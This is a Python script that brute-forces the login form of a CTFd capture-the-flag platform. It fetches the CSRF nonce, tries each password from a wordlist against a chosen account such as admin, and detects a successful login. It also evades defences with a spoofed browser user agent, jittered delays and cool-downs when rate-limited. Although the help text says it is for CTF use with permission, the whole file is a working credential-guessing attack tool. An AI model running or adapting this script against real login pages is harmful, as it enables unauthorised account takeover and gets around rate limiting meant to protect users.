#!/usr/bin/env python3
import argparse, sys, time, random, re
from pathlib import Path
import requests
from bs4 import BeautifulSoup

UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"

def get_nonce(session: requests.Session, login_url: str):
    r = session.get(login_url, headers={"User-Agent": UA}, timeout=15)
    r.raise_for_status()
    soup = BeautifulSoup(r.text, "html.parser")
    el = soup.find("input", {"name": "nonce"})
    if not el or not el.get("value"):
        raise RuntimeError("CSRF nonce not found on login page")
    return el["value"], r

def looks_like_login_page(html: str) -> bool:
    return ("<h1>Login</h1>" in html) or ("Forgot your password?" in html) or ('name="nonce"' in html)

def is_logged_in(session: requests.Session, base_url: str) -> bool:
    r = session.get(f"{base_url}/challenges", headers={"User-Agent": UA}, allow_redirects=True, timeout=15)
    if r.url.endswith("/login") or looks_like_login_page(r.text):
        return False
    return ("Challenges" in r.text and "Login" not in r.text)

def try_password(session: requests.Session, base_url: str, username: str, password: str) -> tuple[bool, str]:
    login_url = f"{base_url}/login"
    nonce, _ = get_nonce(session, login_url)

    data = {
        "name": username,
        "password": password,
        "nonce": nonce,
    }

    r = session.post(login_url, data=data, headers={"User-Agent": UA}, allow_redirects=True, timeout=20)

    if r.status_code == 429:
        return False, "rate_limited"

    if (not looks_like_login_page(r.text)) and is_logged_in(session, base_url):
        return True, r.url

    return False, "invalid"

def main():
    ap = argparse.ArgumentParser(description="CTFd login bruteforce (CTF use only, with permission).")
    ap.add_argument("--url", required=True, help="Base URL, e.g. https://ctf.atlabyte.com")
    ap.add_argument("--user", required=True, help="Username/email (e.g., admin)")
    ap.add_argument("--wordlist", required=True, help="Path to wordlist (e.g., rockyou.txt)")
    ap.add_argument("--delay", type=float, default=0.8, help="Base delay between attempts (seconds)")
    ap.add_argument("--jitter", type=float, default=0.4, help="Random jitter added to delay (seconds)")
    ap.add_argument("--resume", type=int, default=0, help="Start from this line (0-based)")
    ap.add_argument("--proxy", default="", help="HTTP proxy (e.g., http://127.0.0.1:8080) for Burp; leave empty to disable")
    args = ap.parse_args()

    base_url = args.url.rstrip("/")
    wordlist_path = Path(args.wordlist)
    if not wordlist_path.is_file():
        print(f"[!] Wordlist not found: {wordlist_path}", file=sys.stderr)
        sys.exit(2)

    proxies = None
    if args.proxy:
        proxies = {"http": args.proxy, "https": args.proxy}
        print(f"[*] Using proxy: {args.proxy}")

    session = requests.Session()
    session.proxies = proxies or {}
    session.headers.update({"User-Agent": UA})

    print(f"[*] Target: {base_url}  |  user: {args.user}  |  wordlist: {wordlist_path}")
    print(f"[*] Delay: {args.delay}s ± {args.jitter}s   Resume line: {args.resume}")

    with wordlist_path.open("r", encoding="utf-8", errors="ignore") as f:
        for i, raw in enumerate(f):
            if i < args.resume:
                continue
            pwd = raw.strip()
            if not pwd:
                continue

            try:
                ok, info = try_password(session, base_url, args.user, pwd)
            except requests.RequestException as e:
                print(f"[!] Network error on '{pwd}': {e}. Backing off…")
                time.sleep(2.5)
                continue
            except RuntimeError as e:
                print(f"[!] Form parse error: {e}. Retrying after short wait…")
                time.sleep(2.0)
                continue

            if ok:
                print(f"[+] SUCCESS! Username: {args.user}  Password: {pwd}")
                # Optionally print where we landed
                print(f"[+] Redirected to: {info}")
                sys.exit(0)

            if info == "rate_limited":
                print("[!] 429 rate-limited. Cooling down…")
                time.sleep(5 + random.random() * 2)

            delay = max(0, args.delay + random.uniform(-args.jitter, args.jitter))
            time.sleep(delay)

    print("[-] Finished wordlist — no hit.")
    sys.exit(1)

if __name__ == "__main__":
    main()
